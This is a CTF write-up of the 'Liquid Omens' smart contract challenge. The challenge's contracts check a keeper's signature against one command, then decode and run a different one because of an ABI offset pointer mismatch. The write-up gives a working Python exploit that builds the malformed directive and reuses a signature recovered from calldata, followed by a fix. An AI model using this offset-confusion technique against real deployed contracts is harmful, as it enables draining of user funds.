# Liquid Omens — CTF Writeup

**Category**: Smart Contract Exploitation  
**Author**: Ev_om  
**Objective**: Drain ≥ 900 oUSD from the protocol reserve to the player address.

---

## Overview

The challenge deploys a liquidation system with five contracts:

| Contract | Role |
|---|---|
| `BadDebtMarket` | Tracks an underwater borrower position |
| `LiquidationEngine` | Entry point; validates a keeper signature then triggers liquidation |
| `LiquidationVenue` | Holds the oUSD reserve; executes a command during liquidation |
| `DirectivePreviewLib` | Library that parses a "directive" to produce the signed preview |
| `MockERC20` | Simple ERC-20 (collateral token + oUSD) |

The solve condition is `quoteToken.balanceOf(PLAYER) >= 900 ether`.

---

## Vulnerability: ABI Offset Confusion

### How `liquidate` works

`LiquidationEngine.liquidate(bytes directive, bytes signature)` does three things:

1. Parses the directive with `DirectivePreviewLib.load(directive)` to get a `DirectivePreview` (kind + commandHash).
2. Checks `ecrecover(digest, signature) == keeperSigner` — the keeper must have signed the preview.
3. Calls `venue.executeDirective(directive, ...)` which ABI-decodes the directive and executes the embedded command via `address(this).call(command)`.

The keeper signs a commitment to a specific command. The venue then executes whatever command is encoded in the directive. These should be the same — but they are not.

### The parser mismatch

`DirectivePreviewLib.load()` uses a hand-rolled decoder:

```solidity
assembly {
    let base := directive.offset
    mstore(preview, calldataload(base))           // directiveKind = word[0x00]
    commandDataOffset := add(base, COMMAND_DATA_OFFSET)  // fixed at base + 0x60
    commandLength := calldataload(add(base, COMMAND_LENGTH_OFFSET)) // word[0x40]
}
// commandHash = keccak256(directive[0x60 : 0x60+commandLength])
```

It **always** reads command bytes from `directive[0x60]`, regardless of any offset pointer.

`LiquidationVenue.executeDirective()` uses standard Solidity ABI decoding:

```solidity
(uint256 directiveKind, bytes memory command) = abi.decode(directive, (uint256, bytes));
```

For `(uint256, bytes)`, the ABI standard places a pointer at `directive[0x20]` that says where the `bytes` payload actually lives. The decoder **follows that pointer**.

### The attack

By setting the pointer at `directive[0x20]` to `0x80` instead of the canonical `0x40`, the two decoders look at different locations:

```
Offset  Content                          Who reads it
──────────────────────────────────────────────────────────────
0x00    directiveKind = 1               Both
0x20    ABI offset = 0x80               abi.decode (follows pointer to 0x80)
0x40    length = 4                      DirectivePreviewLib (command length)
0x60    0xdaa98890...                   DirectivePreviewLib (hashes this → commandHash)
0x80    length = 4                      abi.decode (reads length here)
0xa0    0x83b3094a...                   abi.decode (executes this)
```

The keeper signs a digest that commits to `keccak256(0xdaa98890)` (the `highlyProfitableTradingStrategy()` selector), but the venue executes `0x83b3094a` (`settleLot()`).

---

## Finding the Keeper Signature

The keeper address `0x458F82Ad288A16cd719Ce818ff9F80ae39f4906B` is not derived from the standard forge-ctf mnemonic. However, examining the deployment transactions reveals the solution.

The last setup transaction in the deployment block calls `recordDirective(bytes)` on the engine with a **65-byte bytes argument** — exactly the size of an ECDSA signature:

```
Selector : d18725a7  (recordDirective(bytes))
Payload  : 65 bytes
  r = 0x08cc167075a9e4c20c8a3881b732ebf246bef699afb9388fcf2e7c0a40e74fc3
  s = 0x77909e53e91a5b9ce45fd83cd43bbba267e7d4840fd9cb0f892f5f9d998ecb33
  v = 0x1b (27)
```

Verifying with `ecrecover`:

```python
digest = keccak256(abi.encode(
    PREVIEW_DOMAIN,         # keccak256("LIQUID_OMENS_PREVIEW_V1")
    chain_id,               # 1
    engine,
    directiveKind,          # 1
    keccak256(bytes.fromhex("daa98890"))  # highlyProfitableTradingStrategy()
))
ecrecover(digest, 27, r, s) == 0x458F82...  # ✓
```

The challenge author pre-signed the keeper signature for `highlyProfitableTradingStrategy()` and stored it on-chain so players could retrieve it. The intended path: read the signature, exploit the parser mismatch to execute `settleLot()` instead.

---

## Why `settleLot()` Wins

```solidity
function settleLot() external onlySelf returns (uint256 payout) {
    payout = stagedQuote;   // 1000 oUSD
    stagedQuote = 0;
    collateralToken.transfer(BURN_ADDRESS, activeCollateral);
    quoteToken.transfer(activeBeneficiary, payout);  // → player
}
```

`executeDirective` sets `activeBeneficiary = player` before calling the command. `settleLot` drains the entire 1000 oUSD reserve to the player in one shot, clearing the 900 oUSD threshold.

`highlyProfitableTradingStrategy()` would only pay `(collateral * 3) / 8` ≈ 60 oUSD — not enough to solve.

---

## Exploit

```python
# Malformed directive: signed as highlyProfitableTradingStrategy, executed as settleLot
directive = (
    (1).to_bytes(32, "big")                        +  # directiveKind
    (0x80).to_bytes(32, "big")                     +  # ABI offset → points to word[4]
    (4).to_bytes(32, "big")                        +  # preview commandLength (read by lib)
    bytes.fromhex("daa98890").ljust(32, b"\x00")   +  # highlyProfitableTradingStrategy (signed)
    (4).to_bytes(32, "big")                        +  # actual commandLength (read by abi.decode)
    bytes.fromhex("83b3094a").ljust(32, b"\x00")      # settleLot (executed)
)

# Pre-stored keeper signature (extracted from deployment calldata)
signature = (
    bytes.fromhex("08cc167075a9e4c20c8a3881b732ebf246bef699afb9388fcf2e7c0a40e74fc3") +
    bytes.fromhex("77909e53e91a5b9ce45fd83cd43bbba267e7d4840fd9cb0f892f5f9d998ecb33") +
    bytes([0x1b])
)

engine.liquidate(directive, signature)
# → player receives 1000 oUSD
# → isSolved() == True
```

---

## Root Cause

The preview library implements a hand-rolled ABI decoder that assumes the `bytes` field always starts at a fixed offset (`0x60`), while the standard ABI decoder honors the user-controlled offset pointer at `0x20`. Signature verification is performed over a different command than the one ultimately executed.

### Fix

Decode the directive once using canonical ABI decoding and derive the signed hash from the decoded bytes:

```solidity
(uint256 directiveKind, bytes memory command) = abi.decode(directive, (uint256, bytes));
bytes32 digest = keccak256(abi.encode(
    PREVIEW_DOMAIN,
    block.chainid,
    address(this),
    directiveKind,
    keccak256(command)
));
if (_recover(digest, signature) != keeperSigner) revert InvalidKeeperSignature();
```

Alternatively, reject any directive whose bytes offset word is not exactly `0x40`.
